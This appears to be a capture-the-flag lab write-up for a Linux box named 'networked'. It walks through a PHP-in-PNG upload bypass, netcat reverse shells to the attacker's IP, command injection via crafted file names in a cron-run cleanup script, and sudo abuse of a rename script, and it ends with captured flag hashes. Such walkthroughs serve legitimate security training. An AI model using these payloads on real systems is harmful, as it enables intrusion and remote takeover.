# Enumeration

| Property              | Value                 |
| --------------------- | --------------------- |
| IP                    | 10.10.10.146          |
| OS family             | Linux                 |
| Ports                 | 22,80                 |
| Domain                |                       |
| Hostname              | networked             |
| Web server            | Apache/2.4.6 (CentOS) |
| Web server language   | PHP 5.4.16            |
| Web server frameworks |                       |

## Foothold
Initial enumeration
- Interesting ports: SSH, HTTP
- OpenSSH 7.4

HTTP
- Site's source says `<!-- upload and gallery not yet linked -->`
- Apache 2.4.6 and PHP 5.4.16
	- PHP 5.4.6 doesn't seem vulnerable by itself
	- Apache 2.4.6 maybe vulnerable
		- multiple/webapps/51193.py
		- linux/webapps/42745.py
- `feroxbuster` 
	- /backup/backup.tar -> gives us the files that are available on the server
	- /lib.php
	- /photos.php -> accessible, shows uploaded photos
	- /uploads
	- /upload.php -> accessible, allows upload
- Abusing upload mechanism
	- Even a .PNG upload attempt gives me an "Invalid image file" error -> was too large
	- File upload can be found at `http://10.10.10.146/uploads/10_10_14_4.png`
	- PNG magic bytes: `89504E470D0A1A0A`
	- The upload checking mechanism checks the file name's extension, but the uploaded file uses the full extension name.
	- Super weird exploit where in this specific combination of Apache and PHP, we can execute PHP by uploading my_image.php.png and visiting the URL
		- We accomplish this by directly pasting PHP code into a PNG file
		- Can get reverse shell with `nc 10.10.14.4 443 -e /bin/bash`

Commands
```bash
curl -I $ip  # Finds Apache 2.4.6 and PHP 5.4.16
feroxbuster --url http://10.10.10.146 --wordlist $DIRBBIG -x txt,php,html

curl 'http://10.10.10.146/upload.php' \
  -X POST \
  -H 'Content-Type: multipart/form-data; boundary=---------------------------2426271983284667371488924263' \
  -H 'Origin: http://10.10.10.146' \
  --data-binary \
  $'-----------------------------2426271983284667371488924263\r\nContent-Disposition: form-data; name="myFile"; filename="centos_phprevy.php.png"\r\nContent-Type: image/png\r\n\r\n-----------------------------2426271983284667371488924263\r\nContent-Disposition: form-data; name="submit"\r\n\r\ngo\041\r\n-----------------------------2426271983284667371488924263--\r\n'

curl 'http://10.10.10.146/uploads/10_10_14_4.php.png?cmd=nc+10.10.14.4+443+-e+%2Fbin%2Fbash'
```
## Privilege escalation

| Property       | Value                      |
| -------------- | -------------------------- |
| Internal ports | 25                         |
| Processes      |                            |
| Architecture   | x86_64                     |
| Kernel version | 3.10.0-957.21.3.el7.x86_64 |
| OS name        |                            |
| Mounts         |                            |
Logged in as `apache`
- Find user `guly` with a Crontab file that runs `/home/guly/check_attack.php` every 3 minutes -> the file is readable by everyone
- check_attack.php checks the uploads directory and uses `nohup /bin/rm -f $path$value` to remove a file that we upload when the filename is not a valid IP address
	- `$value = 10_10_14_4.php.png` -> includes extension(s)
	- Seems good for command injection, e.g. `nohup /bin/rm -f $path$value ; nc 10.10.14.4 80 -e /bin/bash`  -> `$value` = `10_10_10_4;nc 10.10.14.4 80 -e /bin/bash.png`
	- Actually don't have to upload -> can just place a file in there directly lol -> filename = `aaa;nc 10.10.14.4 80 -e /bin/bash` -> try `touch "/var/www/html/uploads/aaa;nc 10.10.14.4 80 -e /bin/bash"` -> doesn't work because of the slashes, try `touch "/var/www/html/uploads/aaa;nc 10.10.14.4 80 -e bash"` -> doesn't work
		- Try base64 encoding. Want to have `$value` = `aaa; bash -c $(echo bmMgMTAuMTAuMTQuNCA4MCAtZSAvYmluL2Jhc2gK | base64 -d)`
		- So try `touch "/var/www/html/uploads/aaa; bash -c $(echo bmMgMTAuMTAuMTQuNCA4MCAtZSAvYmluL2Jhc2gK | base64 -d)"`
		- Doesn't work with `bash -c`, so just go for `touch "/var/www/html/uploads/aaa;"'$(echo bmMgMTAuMTAuMTQuNCA4MCAtZSAvYmluL2Jhc2gK | base64 -d)'` instead -> works!

Privesc as `guly`
- Couldn't check internal ports
- `ps auxww` finds `/usr/bin/python2 -Es /usr/sbin/tuned -l -P` running as `root`
- Maybe some mailservice vuln considering it was found in check_attack.php
- Check processes, /etc/, SUID files, and some more
- Check `$PATH` to find `/usr/local/sbin/changename.sh` which is a bit shady
- Can expand path with the usual directories to find `ss` -> `ss -ltn` reveals port 25 is open for SMTP
- changename.sh can be run as root according to `sudo -l`
	- Looks like another command injection vulnerability as long as the input is valid for `^[a-zA-Z0-9_\ /-]+$`, i.e., no `;` or `&&` or `|` or `$`
	- Not sure how it works, but looks like command injection with limited input capabilities -> second word of each input is executed as a command -> try /tmp/revy.elf

Commands
```bash
whoami
cd /home/guly
cat crontab.guly check_attack.php

# Exploiting check_attack.php
echo 'nc 10.10.14.4 80 -e /bin/bash' | base64  # bmMgMTAuMTAuMTQuNCA4MCAtZSAvYmluL2Jhc2gK
touch "/var/www/html/uploads/aaa;"'$(echo bmMgMTAuMTAuMTQuNCA4MCAtZSAvYmluL2Jhc2gK | base64 -d)'  # Works!

# As guly
PATH="$PATH:/usr/sbin:/usr/local/sbin:/sbin"
ss -ltn  # Port 25 open
cat /usr/local/sbin/changename.sh
# Use curl to get revy.elf into /tmp/revy
sudo /usr/local/sbin/changename.sh
# a /tmp/revy
```
# Data
Users

| Username | Password | Hash | Email | Comments |
| -------- | -------- | ---- | ----- | -------- |
| tyler    |          |      |       |          |
| cameron  |          |      |       |          |
| apache   |          |      |       |          |
| guly     |          |      |       |          |
|          |          |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 95108f21a60647360055219047ad350f |
| -------- | -------------------------------- |
| root.txt | 5984415a8e7e750bdcd83955a585aebf |
# Lessons learned
Misc
- Check `$PATH` during privesc as well and add missing directories
- Try your ideas even if they don't make perfect sense. Different vulnerability could still be there.
- Try exploit ideas even if you don't have proof they work beforehand
- Interactively go through retrieved source code locally sometimes, e.g., with `php -a`, `node`, or `python3`
- Just always run `sudo -l` first. It's worth giving up your shell for if necessary, and if you upgraded your shell you should be fine anyway.
